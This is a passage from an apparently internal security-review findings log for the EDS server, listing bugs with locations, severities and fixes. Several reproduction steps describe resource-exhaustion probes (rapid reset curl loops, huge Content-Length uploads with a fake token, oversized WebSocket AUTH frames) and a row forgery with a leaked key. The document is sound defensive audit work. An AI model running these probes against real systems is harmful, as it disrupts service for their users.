- Where: eds-core/src/main/resources/META-INF/eds-schema.sql:39 ("No BOOLEAN: a flag is an INTEGER"); :215-216 (`stone_administrator BOOLEAN`, `must_change_passphrase BOOLEAN`; also `closed INTEGER` :687 with the same remark); the comment above eds_members :149-152 ("the first version of the EDS is not holding any mechanisms to prevent Authentication Attacks": there is a login delay) and :157-163 (describes three session columns of eds_members: sessions are in eds_sessions); "(#68)" ticket ids at :225-227
- Reproduction: Read the file.
- To close it: Correct the header (two BOOLEAN columns, or state the exception), rewrite or remove the two outdated paragraphs, replace "#68" by what it meant.

### DOC5-2 / R5-AUTHZ-9: Class and method comments which say more or less than the code: "The MasterKey is never changed", PostgreSQL's 1 GB field limit, and the three comments about who may delete or create

- Severity: Info; CONFIRMED (read)
- Status: Open. found by the rewrite of the documents on 2026-12-03
- Scope: Backend
- Relevance: Fix if cheap: comments only; the code is the rule (proposal of 2026-12-03; the owner may overrule)
- Where: managers/MasterKeyManager.java:55-60 (class Javadoc: "The MasterKey is never changed ...": a replacement exists); enums/StandardSetting.java:93-95 (cites PostgreSQL's 1 GB field limit; content is stored in parts); ProcessCircleManager.deleteCircle Javadoc :342 ("can only be performed by the Stone Administrator" while `hasAdminRights()` lets every Circle administrator delete and rotate, see ACCESS-1); ProcessCircleManager.createCircle Javadoc :100 ("cannot be the Stone Administrator" while the code takes any `memberId`); AbstractManager.verifyAccount comment "the delay and the lock" against the createMember Javadoc ("Stone Administrator only") and R5-AUTHZ-3 (any Circle administrator mints accounts by invitation)
- Reproduction: Read the files (R5-AUTHZ-9 by the authz reviewer, the others by the rewrite).
- To close it: Rewrite the five comments to say what the code does.

### DOC5-3: Two texts shown to people say the wrong thing: the entropy refusal asks for "at least 20 random characters", and the refusal of a setting value names the enum, not the key

- Severity: Info; CONFIRMED (read)
- Status: Open. found by the rewrite of the documents on 2026-12-03
- Scope: Backend
- Relevance: Fix if cheap: two strings (proposal of 2026-12-03; the owner may overrule)
- Where: managers/AbstractManager.java:789 (and the comment above it, :787): "Use at least 20 random characters" while the rule is 15 symbols and 128 bits of estimated entropy (`verifyEntropy`); managers/SettingManager.java:429 (`checkNumber`: "Invalid Integer value for '" + setting + "'" prints the enum name such as STREAM_MAX_OBJECT_SIZE, not `eds.stream.max.object.size`)
- Reproduction: Read the files.
- To close it: Word the first text after the rule (15 symbols, 128 bits, or a passphrase of random words); print `setting.getKey()` in the second.

### DOC5-4 / R6-AUTHZ-14 / R6-BBOX-7: Texts of the contract (and so openapi.json) which say something the code does not: the Stone Administrator only, AUTH within 10 seconds, a temporary file for PUT, the token holds the Session, a locked setting, the database alone is not readable

- Severity: Info; CONFIRMED (read)
- Status: Open. found by the rewrite of the documents on 2026-12-03
- Scope: Docs
- Relevance: Fix if cheap: texts; regenerate openapi.json (proposal of 2026-12-03; the owner may overrule)
- Where: eds-core/.../services/openapi/OperationDocumenter.java:235 ("the Stone Administrator only" for SYSOP) and managers/AbstractManager.java:1429 ("only allowed for the Stone Administrator"): the check is role ADMIN, so any administrator passes (ACCESS-1); eds-core/src/main/resources/net/haugr/eds/core/services/openapi/overview.md:123 (AUTH within 10 seconds; SocketHub.java:146 `AUTH_TIMEOUT_SECONDS = 5`); operations/data.md:142-144 ("the PostgreSQL driver first spools the encrypted content to a temporary file": false since the content is stored in parts); DataService.java:408 (createDownloadToken: "The token holds the Session": it holds the object key under the MasterKey, CRYPTO3-2); operations/settings.md:3 ("a locked setting is changed after Members exist": no setting is locked); overview.md:3-4 ("a copy of the database alone is not readable": the content is; names, sizes and the membership graph are, SECURITY.md "What the stone still sees", R5-CRYPTO-8)
- Reproduction: Read the files.
- To close it: Correct the texts and regenerate eds-api/src/main/resources/openapi.json; the first one follows the owner's answer on ACCESS-1.
- Re-found in round 6 (R6-AUTHZ-14): texts say "Stone Administrator" where any ADMIN passes (checked against the row text only; see also DOC5-2)
- Re-found in round 6 (R6-BBOX-7): openapi.json also says one more pre-AUTH place "is closed" where the code (`PreAuthSlots.java :31-34`) admits the newcomer and closes the oldest; AUTH is 5 s (`SocketHub.java :146`), not 10 (overview.md :122-129): the second half is not in the row text

### DOC5-5: `Constants.EDS_VERSION` is hard-coded "2.0-SNAPSHOT" while the contract's `info.version` follows the project version: a release must change both

- Severity: Info; CONFIRMED (read)
- Status: Open. found by the rewrite of the documents on 2026-12-03
- Scope: Backend
- Relevance: Fix if cheap: a release step which can be forgotten (proposal of 2026-12-03; the owner may overrule)
- Where: eds-api/src/main/java/net/haugr/eds/api/common/Constants.java:34 (`EDS_VERSION = "2.0-SNAPSHOT"`, and :67 `SERIAL_VERSION_UID = EDS_VERSION.hashCode()`), used by StatusBean.java:213, ManagementBean.java:195 and the version answer; pom.xml `<version>2.0-SNAPSHOT</version>`; the contract's `info.version`
- Reproduction: Read the files.
- To close it: Derive the version from the build (resource filtering), or a test which fails when the constant and the project version differ; decide whether SERIAL_VERSION_UID should follow the version at all.
- Also (found by the claims check of the documents, 2026-12-03): `eds-quarkus/src/main/resources/application.properties:50` sets `quarkus.datasource.h2.db-version=2.3.232`, but the H2 jar at runtime is 2.4.240 (`pom.xml:103`); the two should agree (test stones only).

### DOC5-6: A name or label which exists already is answered IDENTIFICATION_WARNING (404): status keys, entries, Circles and Data Objects, while an account name gets CONSTRAINT_ERROR

- Severity: Info; CONFIRMED (read)
- Status: Open. found by the rewrite of the documents on 2026-12-03
- Scope: Backend
- Relevance: Fix if cheap: one rule or one sentence in the contract (proposal of 2026-12-03; the owner may overrule)
- Where: managers/StatusManager.createKey:177 ("A status key with the label '...' exists already"), FeatureManager.java:843 (entry name in use, R5-FEAT-9 (b)), ProcessCircleManager.java:302, ProcessDataManager.java:522: IDENTIFICATION_WARNING, which is the answer for "not found"; ProcessMemberManager.java:277, 689: CONSTRAINT_ERROR for an account name
- Reproduction: Read the files.
- To close it: One return code for "the name is taken" (CONSTRAINT_ERROR) in the contract and the code, or one sentence in the contract which says that IDENTIFICATION_WARNING means taken for names; a client change if the code changes.

### R6-AUTHZ-6: Accepting an invitation does not check that the stone is ready

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Fix if cheap: one line; needs an invalid database and an unlocked MasterKey (acceptance needs the MasterKey for the HMAC and the seals, so a locked stone refuses it) (proposal of 2026-12-03; the owner may overrule)
- Where: ProcessMemberManager.perform (INVITATION branch) -> processInvitation (~:1064, no call of throwIfSystemIsNotReady; processRecovery :1037 calls it first)
- Reproduction: Would be confirmed by: with `eds.is.ready` false (invalid database) and the MasterKey unlocked, send an acceptance: it proceeds (the recovery branch and every authenticated request stop at `throwIfSystemIsNotReady`). Not run.
- To close it: `throwIfSystemIsNotReady()` first in `processInvitation`. Impact if not: account, keys and Trustee rows are written into a database the stone declared invalid.

### R6-AUTHZ-7: A rename which only changes the case of the own account name is refused as "already exists"

- Severity: Low; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Fix if cheap: wrong message, the case of an own name cannot be corrected (the Circle rename allows it); small self-contained fix (proposal of 2026-12-03; the owner may overrule)
- Where: ProcessMemberManager.updateOwnAccountName :711-713 (`findMemberByName` finds the own row by `name_lower`, `existing != null` without an id compare); compare ProcessCircleManager.checkAndUpdateCircleName
- Reproduction: Would be confirmed by: `updateMember` with the passphrase and `newAccountName` "Alice" for the account "alice": CONSTRAINT_ERROR "The new Account Name already exists." Not run.
- To close it: Refuse only when `existing != null && !Objects.equals(existing.getId(), member.getId())`; a unit test in the member manager tests.

### R6-AUTHZ-11: A setting is applied in memory before its transaction is known to commit: a failure after it leaves this stone with a value the database does not have

- Severity: Low; SUSPECTED (read-only review, not run); regression of f9ed7aa8
- Status: Open. round 6 (read-only review, not run); regression of f9ed7aa8
- Regression of f9ed7aa8: the in-memory update before the commit is old code (SettingManager at bc13ac3b^ :319-330), but f9ed7aa8 added `SettingsSeal.renew` and the row seal at the flush, which can fail after the memory was changed; the settings changed this way are also more security-relevant now (passphrase floor, CORS, trusted proxies, login delay)
- Scope: Backend
- Relevance: Fix if cheap: administrator-only and a failed commit is rare; the wrong value lives until a restart or reload while the administrator was told the change failed (proposal of 2026-12-03; the owner may overrule)
- Where: SettingManager.persistAndUpdateSetting :454-460 and deleteSetting :449-452 (`settings.set` / `settings.remove` at once); ManagementBean :232 (`SettingsSharing.changed` only on success); SettingManager.perform
- Reproduction: Would be confirmed by: change a setting and force a failure after `processCheckedSettings` (`SettingsSeal.renew` failing, or a conflict at the commit), then read the settings: an error was answered, `Settings` holds the new value, the database the old, no other stone was told. Not run.
- To close it: Apply the change after the commit (`SettingsSharing.afterCommit`, already used in ManagementBean :297) or reload the settings after a failed request.

### R6-AUTHZ-13: An expired invitation which is not yet swept blocks createMember and a rename to its name with "already exists"

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Fix if cheap: a wrong answer for up to an hour (cleared by the sweep); an administrator retry works afterwards (proposal of 2026-12-03; the owner may overrule)
- Where: ProcessMemberManager.createMember :208 and updateOwnAccountName :711 (`findMemberByName != null`, no exception for an expired invitation) against inviteMember :271-272 (has it); the sweep is SanityManager.clearExpired, hourly (and wrong east of UTC, R5-FEAT-1)
- Reproduction: Would be confirmed by: invite "x", wait for the expiry, `createMember` "x" before the next sanity run: ACCOUNT_EXISTS; `inviteMember` "x" works. Not run.
- To close it: Treat an expired invitation as free in all three places, or delete it at the check.

### R6-CRYPTO-2: The MasterKey is installed in memory before the transaction which stores its row has committed (first setup): a lost commit leaves a salt no row names, and a restart makes a new one

- Severity: Low; SUSPECTED (read-only review, not run); regression of 17d1e24e, 6a6373b8
- Status: Open. round 6 (read-only review, not run); regression of 17d1e24e, 6a6373b8
- Regression of 17d1e24e, 6a6373b8: install before the commit is old (`setupMasterKey` at bc13ac3b^ :268-272), but then the key came from the secret alone, so a rolled-back first setup was harmless; 17d1e24e made a random salt per database stored in `eds_masterkey` in that transaction, so a lost commit loses the salt and a restart sets up salt B (what was sealed meanwhile is unreadable); 6a6373b8 moved the install of the request path to `unlockIf`, still before the commit
- Scope: Backend
- Relevance: Fix if cheap: one moment in the life of a stone, negligible likelihood (a failed commit of the very first MasterKey request); worst case the first accounts are unreadable, which is why the fix is wanted although the likelihood is low (proposal of 2026-12-03; the owner may overrule)
- Where: jce/MasterKey.unlockIf :421 (installs when the check returns); MasterKeyManager.processLocked :672-677 and setupMasterKey :824-828 (`install` inside `loadAtStartup`); ManagementBean.loadMasterKey :250-277 (on an EDSException after the install it only marks rollback and still returns `unlocked`)
- Reproduction: Would be confirmed by: a unit test with a JTA stub which throws at the commit after `MasterKeyManager.processLocked` on an empty database: afterwards `MasterKey.isUnlocked()` is true and `eds_masterkey` is empty; then restart the stone: a new `newMasterKey` stretch has a new random salt and the sealed rows of the first run do not open. The later steps (claim code still armed, salt B after the restart) were not traced. Not run.
- To close it: Install after the commit, or on a failed transaction lock the MasterKey again when no `eds_masterkey` row was committed.

### R6-CRYPTO-5: A leaked MasterKey followed by a replacement keeps every row which was forged while the old key was valid: no audit step is written down

- Severity: Info; SUSPECTED (read-only review, not run); regression of b6fbd159, f9ed7aa8
- Status: Open. round 6 (read-only review, not run); regression of b6fbd159, f9ed7aa8
- Regression of b6fbd159, f9ed7aa8: documentation only: the replacement and the row seals did not exist at bc13ac3b^ (a leaked key could not be repaired at all, and a database writer needed no key to forge rows), so the security is not weaker than before; the gap is the missing sentence in the text of the feature we added; the owner decides whether this counts as a regression
- Scope: Docs
- Relevance: Fix if cheap: text only; a row forged with the old valid key passes its seal check by design (not covered by R2-CRYPTO-1, Fixed) (proposal of 2026-12-03; the owner may overrule)
- Where: SECURITY.md :385-395 ("What it gives", "Tampering": recovery "from then on", forgeries during the job); RUNNING.md "Replacing the MasterKey"; MasterKeyRotationManager.seal :408-428
- Reproduction: Would be confirmed by: with the old `rowKey` forge `eds_trustees.trust_level` (a valid `1.<v1>.<mac>`), start a replacement: `seal` verifies with v1 (valid) and `reseal()`s with v2; after the take-over the forged level stays. Not run; it is a design limit, not a code fault.
- To close it: A RUNNING.md audit step after a leak (roles, trust levels, the Stone Administrator mark, settings: what was written with the old valid key before the leak was noticed) and one SECURITY.md sentence; no code change.

### R6-CRYPTO-9: The owner tag of an entry shows to a database reader which entries have the same author

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Docs
- Relevance: Fix if cheap: by design in effect: a database reader already sees the membership graph and the sizes (CRYPTO-8, R5-CRYPTO-8); the row seal was added later and only authenticates the stored value (proposal of 2026-12-03; the owner may overrule)
- Where: EntrySeals.ownerTag :63-67 (deterministic HKDF output per Circle Secret and Member, stored plain in `eds_entries.owner_tag`); EntryEntity.sealFields :189 (sealed against change only); FEATURES.md "What the stone notes" against SECURITY.md :56, :501 (see R6-FEAT-8)
- Reproduction: Would be confirmed by: `SELECT owner_tag, count(*) FROM eds_entries GROUP BY 1` after two Members post. Not run.
- To close it: Say it in SECURITY.md next to the "not covered" list; no code change.

### R6-CRYPTO-10: `unlockIf` and `refreshVersions` can replace each other's `Installed` (the last writer wins)

- Severity: Info; SUSPECTED (read-only review, not run); regression of 17d1e24e, 6a6373b8
- Status: Open. round 6 (read-only review, not run); regression of 17d1e24e, 6a6373b8
- Regression of 17d1e24e, 6a6373b8 (b6fbd159 for the refresh): `installed` held one value set only by `install` / `lock` at bc13ac3b^; the multi-version set (17d1e24e), `unlockIf` (6a6373b8) and `refreshVersions` (b6fbd159) are ours; `unlockIf` does `installed.set(tried)` where `addVersion` / `switchTo` use `updateAndGet`, so a version added between the trial and the `set` is lost until the next refresh (about a minute)
- Scope: Backend
- Relevance: Fix if cheap: negligible likelihood and it heals at the next refresh; may be dropped (proposal of 2026-12-03; the owner may overrule)
- Where: jce/MasterKey.unlockIf :405-424 (`installed.set(tried)`) against addVersion / switchTo / refreshVersions (ManagementBean :314, MasterKeyManager :376, `updateAndGet`)
- Reproduction: Suspected only; the window needs two requests on a locked stone plus a refresh, reachability not shown (triage: PARTLY). A concurrent unit test would show it. Not run.
- To close it: `updateAndGet` keeping an existing set.

### R6-CRYPTO-12: `Circle.toString()` prints the external Circle key

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Fix if cheap: hardening: matters only if some code ever logs a Circle (proposal of 2026-12-03; the owner may overrule)
- Where: eds-api/.../dtos/Circle.java :240-248 (prints `circleKey`; `Trustee.toString` omits its keys deliberately)
- Reproduction: Read the file. A coarse grep found no logger call, concatenation or `toString` of a Circle DTO in any main or client code (java, ts, js, kt); only tests call it. Not run.
- To close it: Drop `circleKey` from `toString` (one line, no model change).

### R6-HTTP-5: A stream place is taken before the response is written and given back only by the writer, with a lease of an hour: a cancelled request may keep it

- Severity: Low; SUSPECTED (read-only review, not run); regression of 95e790fe
- Status: Open. round 6 (read-only review, not run); regression of 95e790fe
- Regression of 95e790fe: `StreamLimit` does not exist at bc13ac3b^ (the lambda held nothing); 95e790fe takes the place before the response is returned and releases it only inside the writer, and also introduced the expiry which bounds the damage (abbe62c2, 9acb3be8, 3e24b752 only changed the class and the sharing)
- Scope: Backend
- Relevance: Fix if cheap: with the topic "Simple source-independent limits on slow bodies and downloads" (the class of HTTP4-4): the Member (6 places) or the stone (16) cannot download until the lease ends; a window of a few milliseconds; a hostile Member gets only a temporary denial (proposal of 2026-12-03; the owner may overrule)
- Where: DataService.java :282-293 (`reserveStream` in `content`), :332-340 (`streamOf`, the only `place.release()`); StreamLimit.take :219-254 (lease = `eds.stream.transaction.timeout.seconds`, default 3600)
- Reproduction: Would be confirmed by: GET content for 6 objects with a client which resets the connection right after the request (`curl --max-time 0.001` in a loop), then `GET /status` (stream inventory) or retry a download as the same Member: if the places stay, the Member gets MEMBER_BUSY until the lease ends. Whether RESTEasy calls the writer for a closed connection needs a run (cannot tell by reading). Not run.
- To close it: Take the place inside the `StreamingOutput`, or also release it from the request end / close handler.

### R6-HTTP-7: Responses with inline content and pages of entries are built whole in memory with no response budget, and the body budget counts its own bodies once while holding them twice

- Severity: Low; SUSPECTED (read-only review, not run); regression of 996f91e0
- Status: Accepted (small groups: needs many concurrent large reads, a hostile Member or a very large Circle; temporary; the exposure is not larger than before). round 6 (read-only review, not run); regression of 996f91e0
- Regression of 996f91e0 (47019591 touched it): the request side only: `BodyReceiver` (Buffer plus the `getBytes()` copy in `Pending.arrived` :290-298, the budget given back at arrival before the request is handled) is new code of 996f91e0; the exposure is no larger than at bc13ac3b^, where bodies were unbudgeted, so the owner decides whether it counts; the response side (FetchDataManager, MAX_ENTRY_PAGE 200, SocketHub 32 M queue, the inline default 10485760) is identical at bc13ac3b^ and independent
- Scope: Backend
- Relevance: Accept: any Member can do it only by many parallel large reads; temporary (proposal of 2026-12-03; the owner may overrule)
- Where: FetchDataManager.readSmallDataObject :199-229 (decrypted byte[], then Base64 in the JSON); FeatureManager.entries with Constants.MAX_ENTRY_PAGE 200 and a 70000-byte kind; SocketHub MAX_PENDING_SENT 32 M characters (:135, :1425); ContentCopier.copyInMemory; BodyReceiver.Pending.arrived :290-298
- Reproduction: Would be confirmed by: store a 10 MiB inline object (the default maximum), start 30 `GET /api/v1/data/{id}` at once against a stone with `-Xmx256m`; add 200 chat messages of 70000 bytes and LIST 200 on 20 connections: expect OutOfMemoryError or long GC pauses, and for the second case a connection closed with 1013 "too much waiting". Not run.
- To close it: Stop a page of entries at about 4 MiB, count inline responses against a budget (or lower the inline default), release the Buffer earlier.

### R6-HTTP-8: Upload requests do database work before the Session is verified (a transaction of an hour is opened and a query runs)

- Severity: Low; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Fix if cheap: one cheap query per anonymous request; the real question (an unread body of a bad-token upload) needs a run (proposal of 2026-12-03; the owner may overrule)
- Where: ShareBean.uploadContent :327-349 (`StreamTransaction.run(... 3600 s)`, then `findCircleIdOfData` before `perform` verifies); ShareBean.processData :386-401 (`circlesOf` before `perform`); UploadDataManager.perform :99-136; the upload is exempt from BodyLimit by path
- Reproduction: Would be confirmed by: `PUT /api/v1/data/AAAA/content` with `Authorization: Bearer AAAA` and a 1 GiB `Content-Length` at 200 requests a second, then look at the pool and the log; and whether the unread body is read or discarded. By reading: the query returns null (no throw, no oracle) and the transaction ends at once on the 401, so the hour is only a timeout, not a hold. Not run.
- To close it: Verify the Session first; `Connection: close` on a non-2xx answer to an unread body.

### R6-HTTP-10: `eds.data.max.inline.size` can be set above what the HTTP layer and the heap budget can serve

- Severity: Low; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Fix if cheap: a Stone Administrator mistake only; no default hits it; the setting is shared by all stones (proposal of 2026-12-03; the owner may overrule)
- Where: SettingManager.java :280 (range 1 to 1,048,576,000 for STREAM_MAX_OBJECT_SIZE and DATA_MAX_INLINE_SIZE); BodyCounter.limit :94-98 (Base64 + 1 MiB, about 1.33 GB); BodyReceiver.budget :106-108 (heap/4); application.properties max-body-size 1100M
- Reproduction: Would be confirmed by: set `eds.data.max.inline.size` to 1000 MiB (the check allows it), then `addData` with 20 MiB inline: every inline write above the budget answers 503, whatever the load. Not run.
- To close it: `checkLongRange` upper bound of 64 MiB (or refuse above the budget divided by 2) for DATA_MAX_INLINE_SIZE only.

### R6-HTTP-11: The status and the log are blind to the refusals of the first HTTP layer (413, 408, 503, the redirect and 426), and short-lived under a flood

- Severity: Info; SUSPECTED (read-only review, not run); regression of 703ce1c1, 996f91e0
- Status: Accepted (small groups: observability only). round 6 (read-only review, not run); regression of 703ce1c1, 996f91e0
- Regression of 703ce1c1, 996f91e0: reach widened: BodyLimit refused before `StatusFilter` already at bc13ac3b^, but 703ce1c1 added `SecureTransport` (redirect / 426) and 996f91e0 `BodyReceiver` (408 / 413 / 503), both answering before JAX-RS without being counted; plain HTTP was simply served and counted at bc13ac3b^
- Scope: Backend
- Relevance: Accept: observability only, nothing is lost or leaked (proposal of 2026-12-03; the owner may overrule)
- Where: BodyLimit.refuse, BodyReceiver, SecureTransport.check (Vert.x filters) against StatusFilter (JAX-RS, counts only what reaches it); CommonService.runRequest logs INFO per request (:174); log rotation 10M x 5 (accessories/podman/stone :1333-1336, eds.sh :860-863)
- Reproduction: Would be confirmed by: 1000 requests with `Content-Length: 99999999999` (answered 413) and a plain HTTP request to a stone with a certificate, then `GET /status`: the request and failure counts do not show them. Not run.
- To close it: Count the refusals in `StatusCollector`.

### R6-HTTP-12: `RequestSource` says the socket layer sets the source of a frame with `with(String)`, and nothing calls it

- Severity: Info; SUSPECTED (read-only review, not run); regression of af5dd6fd
- Status: Open. round 6 (read-only review, not run); regression of af5dd6fd
- Regression of af5dd6fd: `RequestSource` does not exist at bc13ac3b^; its Javadoc is the claim of the new code and nothing calls `with` (grep: only `current()` and `install`)
- Scope: Backend
- Relevance: Fix if cheap: a trap in new code; no frame takes a source-limited place today (proposal of 2026-12-03; the owner may overrule)
- Where: eds-core/.../source/RequestSource.java :25-34 (Javadoc), SocketHub (no use); `Crypto.passphraseLimit.take`, `StreamLimit.take` and AuthLimitBean read `RequestSource.current()`
- Reproduction: `grep -rn "RequestSource.with"` finds no caller; a frame handled on a pool thread has `RequestSource.current() == null`. Not run.
- To close it: Delete the sentence, or wrap the frame handler with `with`.

### R6-HTTP-14: The TLS certificate is read at the start only, and a vanished WebSocket client stays present for five minutes

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Accepted (small groups: operations; the deployment (TLS in the stone or at a proxy) is undecided). round 6 (read-only review, not run)
- Scope: Ops
- Relevance: Accept: the recommended deployment ends TLS at a proxy, so the certificate part matters only with `EDS_TLS_CERT`; the deployment is not decided (proposal of 2026-12-03; the owner may overrule)
- Where: application.properties :67-69 (`quarkus.http.ssl.certificate.files`, no `certificate.reload-period`), `quarkus.http.idle-timeout=5M`; SocketEndpoint (no ping / pong)
- Reproduction: Would be confirmed by: replace the certificate files of a running stone and check the served certificate; pull the network cable of a client with a joined Circle and watch `presence` for 5 minutes. Not run.
- To close it: `quarkus.http.ssl.certificate.reload-period`; a WebSocket ping.

### R6-HTTP-15: The first WebSocket frame is parsed in full, with numbers of any length, before the AUTH is looked at

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Accepted (small groups: the cost is probably small (not measured); the frame is capped at 64 KiB before the AUTH). round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Accept: not worth a fix unless measured (proposal of 2026-12-03; the owner may overrule)
- Where: SocketCodec.parse :55-89 (every field, `longValueExact`); SocketHub.handleFirst :671-685; MAX_PENDING_RECEIVED_BEFORE_AUTH 64 KiB (:152)
- Reproduction: Would be confirmed by: connect and send `{"type":"AUTH","after":<60000 digits>}` in a loop from 8 connections and measure the CPU of the stone. Triage: PARTLY, cost of a 60,000-digit number probably a few ms, not "quadratic tens of ms". Not run.
- To close it: Nothing unless a measurement shows more; else read the AUTH fields first.

### R6-DATA-4: Two logins of one Member at the session limit, at the same moment, give one "busy"

- Severity: Low; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Fix if cheap: clients retry and it succeeds; needs a Member at the limit and two logins together (Rune and Tolk) (proposal of 2026-12-03; the owner may overrule)
- Where: ProcessMemberManager.loginMember :532-535 (`findSessions`, then `removeSession` of the oldest, no Member lock; other paths use `lockAndRereadMember`); CommonDao.removeSession :756
- Reproduction: Would be confirmed by: a Member with `eds.session.max.per.member` Sessions, two simultaneous logins: one answers SERVICE_BUSY (StaleStateException deleting the same oldest Session, mapped to busy by b4007a18; unmapped at bc13ac3b^). Not run; whether the login delay (AuthLimitBean.admit) serialises two logins of one account: cannot tell.
- To close it: `lockMemberIfThere` before `findSessions`, or delete the surplus by `delete ... where id in (...)` ignoring the count.

### R6-DATA-7: A stone whose clock differs by more than two minutes from its peers hears nothing from them, with no trace above debug

- Severity: Low; SUSPECTED (read-only review, not run); regression of d05fd899, b6fbd159
- Status: Open. round 6 (read-only review, not run); regression of d05fd899, b6fbd159
- Regression of d05fd899, b6fbd159: reach widened: the age drop (`MAX_AGE_MILLIS` 120 s, debug line) is old (bc13ac3b^ Peers :520), but the channel carried only the withdrawn status keys and the socket fan-out; d05fd899 put the settings change on it and b6fbd159 the MasterKey take-over (and the rotation-wait messages of PeerStartup), and a skewed stone has no gap for `onGap` to heal
- Scope: Backend
- Relevance: Fix if cheap: only with two stones on one database and no time synchronisation (proposal of 2026-12-03; the owner may overrule)
- Where: peers/Peers.java :522-527 (`Math.abs(now - sent) > MAX_AGE_MILLIS` or `sent < connectedAt` returns at debug level before `check` / `lastHeard`), :87; nothing in StatusResponse tells it
- Reproduction: Would be confirmed by: two stones on one PostgreSQL, one clock set 3 minutes ahead; a settings change or a MasterKey replacement on the other is never applied (`reloadSettings` / `reloadMasterKey` not called, no WARN), `stones()` is empty. Not run.
- To close it: A WARN once per sender and minute when a message is dropped for its age; show it in the status.

### R6-DATA-8: The listening connection goes back to the pool still LISTENing when the loop ends with an exception

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Accepted (small groups: negligible: only a RuntimeException in the listener leaves a live connection LISTENing (an SQLException normally means a dead connection, which Agroal drops)). round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Accept: negligible (proposal of 2026-12-03; the owner may overrule)
- Where: peers/PostgresPeers.java :177-203 (`listen`: try-with-resources on `source.open()`, no UNLISTEN; `close()` :165); DatabaseProducer.connectionSource :112-115 (pooled Agroal connections)
- Reproduction: Would be confirmed by: force `peers.connect(...)` or `received` to throw a RuntimeException in the listener on PostgreSQL, then look at `pg_listening_channels()` on a pooled session later used by a request. Not run.
- To close it: `UNLISTEN *` before the close, or `abort()` the connection.

### R6-DATA-9: A lookup of a Data Object by bare `dataName` takes the newest object of that name over all Circles of the Member

- Severity: Low; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Fix if cheap: the wrong object for scripts; the API says "by dataId or dataName"; no leak (proposal of 2026-12-03; the owner may overrule)
- Where: MetadataEntity.java :50-57 (`metadata.findByMemberAndName`, `order by m.id desc`, no Circle or folder condition); DataDao.java :291; FetchDataManager.java :137
- Reproduction: Would be confirmed by: two Circles with an object `report.pdf`, `FetchDataRequest` with `dataName` and no Circle or folder: the newest by id wins. Membership is checked, so nothing leaks. Not run.
- To close it: Require `circleId` (and the folder) with the name, or answer an ambiguous name with a warning.

### R6-DATA-10: All writes which add stored bytes serialise on the one `eds_versions` row

- Severity: Info; SUSPECTED (read-only review, not run); regression of 00ae132a
- Status: Accepted (small groups: the intended design of 00ae132a, a cost not a defect; the load test numbers decide). round 6 (read-only review, not run); regression of 00ae132a
- Regression of 00ae132a: the cost of the intended design: `lockStoredBytes` and `StorageCeiling.confirm` do not exist at bc13ac3b^ (only the unlocked `check`); 00ae132a added the row lock to close R2-DATA-5, as the last lock of the transaction; listed as a regression because it is a new serialisation point, the owner decides whether it counts
- Scope: Backend
- Relevance: Accept: not a flaw (proposal of 2026-12-03; the owner may overrule)
- Where: CommonDao.lockStoredBytes :713, lockForTheFirstAccount (both `select ... from VersionEntity` FOR UPDATE); StorageCeiling.confirm :94
- Reproduction: Confirm with the load test numbers for chat writes (the 30 minute test of cffe3959 ran 14,221,035 requests with 0 failed and 0 deadlocks). Not run for this finding.
- To close it: Nothing, unless the load test shows a limit; then a counter per stone instead of a row lock.

### R6-DATA-12: The sanity job is exclusive only where a Claims source is installed (PostgreSQL)

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Accepted (small groups: H2 is the test system; the reviewer says itself it is no problem). round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Accept: a note (proposal of 2026-12-03; the owner may overrule)
- Where: SanitizerSchedule.runSanitizing (`Claims.tryClaim(Claims.SANITY, 0)`); PeerStartup.java :80 (Claims installed only for PostgreSQL)
- Reproduction: Read the files; two H2 stones cannot share a database anyway. Not run.
- To close it: Nothing.

### R6-DATA-13: Two small windows: a rotation between the Trustee read and the content read of an inline fetch, and a status key in `validKeys` after a withdraw

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Accepted (small groups: negligible: the first window is under the 5 s grace of the retiring secret, the second is cleared by the peers message and on a gap). round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Accept: a note (proposal of 2026-12-03; the owner may overrule)
- Where: FetchDataManager.readSmallDataObject :199-232 (content in one statement; RotationBean.GRACE_MILLIS = 5000); StatusBean (`KEY_WITHDRAWN` handler :111; unknown tokens fall through to the Session check)
- Reproduction: Cannot tell by reading (a); (b) negligible. Not run.
- To close it: Nothing.

### R6-FEAT-3: Removing a parent entry removes its children without the child's remove rule, and a closed child dies with its open parent

- Severity: Low; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Owner decision: whether the parent's rule covers its descendants (a design question; the cascade is documented as designed); the closed-child hole is a cheap fix (proposal of 2026-12-03; the owner may overrule)
